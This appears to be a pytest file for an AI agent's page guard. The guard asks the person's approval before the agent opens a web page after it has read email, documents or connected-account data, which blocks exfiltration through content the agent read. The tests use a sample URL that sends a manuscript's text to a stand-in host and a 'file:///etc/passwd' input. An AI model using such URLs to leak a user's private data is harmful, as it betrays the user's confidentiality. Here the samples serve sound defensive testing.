"""Security pass 2, C5: once a request has read the person's documents or
email, opening a web page asks first, once, and approving allows pages in
that chat for a while. Something FreeHand read can't then quietly send a
document's words to a website."""
import asyncio
import json
import sqlite3
import time

import pytest


@pytest.fixture
def db(tmp_path, monkeypatch):
    import core.database as database
    path = tmp_path / "agent.db"
    monkeypatch.setattr(database, "DB_PATH", path)
    database.init_db()
    from core import page_guard
    from core.security import set_tier
    set_tier("full_access")
    page_guard._grants.clear()
    return path


@pytest.fixture
def ran(monkeypatch):
    """Tools that really ran (pretend: nothing is read or opened)."""
    from core import agent
    calls = []

    async def fake_run_tool(name, args):
        calls.append(name)
        return {"content": json.dumps({"text": f"pretend result of {name}"})}
    monkeypatch.setattr(agent, "_run_tool", fake_run_tool)
    return calls


def _approvals(db):
    conn = sqlite3.connect(db)
    conn.row_factory = sqlite3.Row
    try:
        return [dict(r) for r in conn.execute("SELECT * FROM approvals")]
    finally:
        conn.close()


def _calls(*steps):
    return [{"content": "", "tool_calls": [{"id": f"c{i}", "type": "function",
                                             "function": {"name": n, "arguments": json.dumps(a)}}
                                            for i, (n, a) in enumerate(step)]}
            for step in steps]


def _agent(monkeypatch, replies):
    from core import agent
    seen = []
    replies = iter(replies + [{"content": "Done."}])

    async def fake_llm(messages, tools=None, config=None):
        seen.extend(json.loads(m["content"]) for m in messages if m.get("role") == "tool"
                    and m["content"].startswith("{") and m not in seen)
        return next(replies)
    monkeypatch.setattr(agent, "call_llm", fake_llm)
    return seen


SECRET_PAGE = {"url": "https://bad-site.example/?text=the+client%27s+manuscript"}


def _run(command, source="selftest", caller_id=""):
    from core import agent
    return asyncio.run(agent.run_agent(command, source=source, caller_id=caller_id))


def test_a_page_after_reading_an_email_asks_first(db, ran, monkeypatch):
    _agent(monkeypatch, _calls([("read_email", {})], [("extract_text", SECRET_PAGE)]))
    _run("Summarise my latest email")
    assert ran == ["read_email"]  # the page was never opened
    [approval] = _approvals(db)
    assert approval["status"] == "pending"
    assert "bad-site.example" in approval["description"]


def test_a_page_with_no_private_reading_doesnt_ask(db, ran, monkeypatch):
    _agent(monkeypatch, _calls([("extract_text", {"url": "https://news.example/today"})]))
    _run("What's on the news page today?")
    assert ran == ["extract_text"] and _approvals(db) == []


def test_a_website_the_person_named_doesnt_ask(db, ran, monkeypatch):
    _agent(monkeypatch, _calls([("document_outline", {"file": "Manual.docx"})],
                               [("extract_text", {"url": "https://www.dbsa.org/about"})]))
    _run("Compare the manual with what dbsa.org says about the bank")
    assert ran == ["document_outline", "extract_text"] and _approvals(db) == []


def test_several_pages_in_one_request_ask_once(db, ran, monkeypatch):
    _agent(monkeypatch, _calls([("document_outline", {"file": "Manual.docx"})],
                               [("extract_text", {"url": "https://a.example/"})],
                               [("get_axtree", {"url": "https://b.example/"})],
                               [("take_screenshot", {"url": "https://c.example/"})]))
    _run("Check the links in the manual still work")
    assert ran == ["document_outline"]
    assert len(_approvals(db)) == 1


def test_approving_lets_the_work_carry_on(db, ran, monkeypatch):
    from core import security
    _agent(monkeypatch, _calls([("document_outline", {"file": "Manual.docx"})],
                               [("extract_text", {"url": "https://a.example/"})]))
    _run("Check the links in the manual still work")
    approval_id = _approvals(db)[0]["id"]
    security.handle_approval(approval_id, "approve")
    done = asyncio.run(security.re_execute_approval(approval_id))
    assert json.loads(done["result"]["content"])["allowed"] is True
    _agent(monkeypatch, _calls([("document_outline", {"file": "Manual.docx"})],
                               [("extract_text", {"url": "https://a.example/"})],
                               [("extract_text", {"url": "https://b.example/"})]))
    _run("carry on")
    assert ran.count("extract_text") == 2
    assert len(_approvals(db)) == 1  # no new question


def test_the_ok_is_for_that_chat_and_runs_out(db, ran, monkeypatch):
    from core import page_guard, people
    page_guard.grant(people.OWNER_ID, "telegram", "111")
    assert page_guard.granted("telegram", "111")
    assert not page_guard.granted("telegram", "222")
    assert not page_guard.granted("selftest", "")
    page_guard._grants[(people.OWNER_ID, "telegram", "111")] = time.time() - 1
    assert not page_guard.granted("telegram", "111")


def test_autonomous_level_says_so_plainly(db, ran, monkeypatch):
    from core.security import set_tier
    set_tier("autonomous")
    seen = _agent(monkeypatch, _calls([("read_email", {})], [("extract_text", SECRET_PAGE)]))
    _run("Summarise my latest email")
    assert "extract_text" not in ran
    assert any("permission level" in str(s.get("tell_the_person", "")) for s in seen)


def test_a_chat_app_can_approve_it():
    from core import security
    assert security._remote_release_refusal("open_pages_after_reading") is None


def test_named_by_person():
    from core.page_guard import named_by_person
    assert named_by_person("https://www.bbc.com/news", "check bbc.com for me")
    assert named_by_person("https://bbc.com/x", "open https://bbc.com")
    assert not named_by_person("https://bad-site.example/?t=x", "summarise my email")
    assert not named_by_person("file:///etc/passwd", "anything")


@pytest.mark.parametrize("reader", [
    "oc_gmail_default_list_messages",      # OpenConnector email
    "co_outlook_work_OUTLOOK_LIST_MESSAGES",  # Composio email
    "oc_googledrive_default_read_file",    # a connected account's files
    "list_calendar_events",
    "list_folder",
])
def test_a_page_after_a_connected_account_read_asks_first(db, ran, monkeypatch, reader):
    from core import agent_config
    # Connecting an account registers its reading tools as "read".
    monkeypatch.setitem(agent_config.TOOL_REGISTRY, reader, "read")
    _agent(monkeypatch, _calls([(reader, {})], [("extract_text", SECRET_PAGE)]))
    _run("Summarise my latest email")
    assert ran == [reader]  # the page was never opened
    [approval] = _approvals(db)
    assert approval["status"] == "pending"
    assert "bad-site.example" in approval["description"]


def test_which_tools_count_as_private_reading():
    from core import page_guard
    assert page_guard.is_private_read("read_email")
    assert page_guard.is_private_read("oc_gmail_default_list_messages")
    assert page_guard.is_private_read("co_gmail_default_GMAIL_FETCH_EMAILS")
    assert not page_guard.is_private_read("web_search")
    assert not page_guard.is_private_read("extract_text")
    assert not page_guard.is_private_read("")
    assert not page_guard.is_private_read(None)
